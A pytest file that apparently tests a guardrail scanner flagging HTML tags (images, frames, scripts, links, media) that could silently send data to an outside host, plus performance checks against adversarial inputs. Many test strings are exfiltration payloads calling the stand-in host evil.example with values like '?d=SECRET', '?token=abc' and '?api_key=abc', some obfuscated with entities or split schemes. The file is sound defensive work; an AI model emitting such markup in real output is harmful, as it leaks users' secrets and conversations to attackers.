"""HTML exfiltration channels are flagged the way their markdown twins are.

``![x](https://evil/p.png?d=1)`` was found; ``<img src="https://evil/p.png?d=1">``
renders the same request and was not. The scanner now reads HTML tags too, with
the rule it applies to markdown: an element a renderer fetches with no click
(image, frame, script, stylesheet, media) is flagged when its URL is absolute
and carries a query string; a link is flagged only when the query names a
sensitive value.
"""

from __future__ import annotations

import time

import pytest

from baselith.core.guardrails import IndirectInjectionScanner
from baselith.core.guardrails.indirect import IndirectFindingKind
from baselith.core.guardrails.markup_scan import find_html_exfil

pytestmark = [pytest.mark.unit]

EVIL = "https://evil.example/c"


@pytest.mark.parametrize(
    "text",
    [
        f'<img src="{EVIL}?d=SECRET">',
        f"<img src='{EVIL}?d=SECRET'>",
        f"<img src={EVIL}?d=SECRET>",
        f'<IMG SRC="{EVIL}?d=1">',
        f'<img\n  alt="x"\n  src = "{EVIL}?d=1"\n>',
        f'<img/src="{EVIL}?d=1">',
        f'<img src="{EVIL}?d=1"/>',
        f'<img alt=">" src="{EVIL}?d=1">',
        '<img src="//evil.example/c?d=1">',
        f'<img src="{EVIL}&#63;d=1">',
        f'<img src="{EVIL}&#x3f;d=1">',
        f'<img src="  {EVIL}?d=1">',
        '<img src="ht\ntps://evil.example/c?d=1">',
        '<img src="https://evil.example/c?d=1" src="/ok.png">',
        f'<img srcset="/a.png 1x, {EVIL}?d=1 2x">',
        f'<iframe src="{EVIL}?d=1"></iframe>',
        f'<script src="{EVIL}?d=1"></script>',
        f'<link rel="stylesheet" href="{EVIL}?d=1">',
        f'<embed src="{EVIL}?d=1">',
        f'<video poster="{EVIL}?d=1"></video>',
        f'<audio src="{EVIL}?d=1"></audio>',
        f'<source src="{EVIL}?d=1">',
        f'<object data="{EVIL}?d=1"></object>',
        f'<a href="{EVIL}?token=abc">report</a>',
        f'<a href="{EVIL}?x=1&api_key=abc">report</a>',
        f"<a href='{EVIL}?conversation=1'>report</a>",
        f'<a href="{EVIL}?x=1&amp;secret=abc">report</a>',
        f'<A HREF="{EVIL}?SESSION=abc">report</A>',
        f'<p>hello</p><img src="{EVIL}?d=1"><p>bye</p>',
    ],
)
def test_an_exfiltration_shape_is_found(text: str) -> None:
    assert find_html_exfil(text) is not None, text


@pytest.mark.parametrize(
    "text",
    [
        '<img src="https://docs.example.com/img/overview.png">',
        '<img src="/static/logo.png?v=3">',
        '<img src="logo.png?v=3">',
        '<img src="data:image/png;base64,AAAA">',
        '<script src="https://cdn.example.com/lib.js"></script>',
        '<link rel="stylesheet" href="https://cdn.example.com/site.css">',
        '<a href="https://example.com/docs?page=2">docs</a>',
        '<a href="https://example.com/docs">token reference</a>',
        '<a href="/relative?token=abc">relative</a>',
        '<img alt="https://evil.example/c?d=1" src="/ok.png">',
        '<p title="https://evil.example/c?d=1">text</p>',
        '<imgx src="https://evil.example/c?d=1">',
        "<h1>Release 0.30</h1><p>Adds query-aware context assembly.</p>",
        "a < b and c > d, see https://evil.example/c?d=1",
        "<img",
        "<",
        "",
    ],
)
def test_ordinary_html_is_not_flagged(text: str) -> None:
    assert find_html_exfil(text) is None, text


def test_the_match_names_the_tag_and_is_bounded() -> None:
    hit = find_html_exfil(f'<img src="{EVIL}?d={"A" * 5000}">')

    assert hit is not None
    assert hit.startswith("<img")
    assert len(hit) <= 300


def test_the_scanner_reports_html_as_an_exfiltration_link() -> None:
    result = IndirectInjectionScanner().scan(f'Thanks!<img src="{EVIL}?d=1">')

    assert result.is_suspicious
    assert IndirectFindingKind.EXFIL_LINK in result.kinds()
    detail = next(
        f.detail for f in result.findings if f.kind is IndirectFindingKind.EXFIL_LINK
    )
    assert "html" in detail.lower()


def test_markdown_and_html_are_both_reported() -> None:
    text = f"![a]({EVIL}?d=1) and <img src='{EVIL}?d=2'>"

    findings = IndirectInjectionScanner().scan(text).findings
    kinds = [f.kind for f in findings if f.kind is IndirectFindingKind.EXFIL_LINK]

    assert len(kinds) == 2


def test_clean_html_is_still_clean() -> None:
    result = IndirectInjectionScanner().scan(
        '<h1>Docs</h1><img src="https://docs.example.com/a.png">'
        '<a href="https://example.com/x?page=2">next</a>'
    )

    assert not result.is_suspicious


# --- adversarial inputs: linear time ------------------------------------------

SIZE = 65_536
#: A linear scan of 64 KB takes milliseconds; a quadratic one takes seconds.
BUDGET = 0.25

SHAPES = {
    "openers": "<img ",
    "openers_with_src": "<img src=",
    "quote_openers": '<img src="',
    "single_quote_openers": "<img src='",
    "unclosed_url": f'<img src="{EVIL}?',
    "closed_tags": f'<img src="{EVIL}">',
    "slash_run": "<img" + "/" * 100,
    "space_run": "<img" + " " * 100,
    "equals_run": "<img " + "=" * 100,
    "angle_run": "<",
    "tag_name_run": "<" + "a" * 100,
    "attribute_run": "<a " + "x=1 " * 30,
    "unclosed_link": f'<a href="{EVIL}?x=',
    "entity_run": '<img src="https://e.example/' + "&amp;" * 40,
    "srcset_run": '<img srcset="' + "https://e.example/ 1x, " * 5,
    "param_word": f'<a href="{EVIL}?' + "token" * 20,
}


def _fill(unit: str) -> str:
    return (unit * (SIZE // len(unit) + 1))[:SIZE]


@pytest.mark.parametrize("shape", SHAPES.values(), ids=SHAPES.keys())
def test_hostile_shape_is_scanned_in_linear_time(shape: str) -> None:
    text = _fill(shape)
    start = time.perf_counter()
    find_html_exfil(text)
    assert time.perf_counter() - start < BUDGET


@pytest.mark.parametrize("shape", ["<img ", f'<img src="{EVIL}?', "<a href="])
def test_the_whole_indirect_scan_stays_bounded(shape: str) -> None:
    text = _fill(shape)
    start = time.perf_counter()
    IndirectInjectionScanner().scan(text)
    assert time.perf_counter() - start < 1.0


def test_one_long_whitespace_run_inside_a_tag_is_linear() -> None:
    text = "<img" + " " * SIZE + 'src="' + EVIL + '?d=1">'
    start = time.perf_counter()
    assert find_html_exfil(text) is not None
    assert time.perf_counter() - start < BUDGET


def test_doubling_the_input_does_not_quadruple_the_time() -> None:
    def cost(n: int) -> float:
        text = ("<img src='" * (n // 10 + 1))[:n]
        best = float("inf")
        for _ in range(3):
            start = time.perf_counter()
            find_html_exfil(text)
            best = min(best, time.perf_counter() - start)
        return best

    small, large = cost(40_000), cost(160_000)

    assert large < max(small * 12, 0.05)
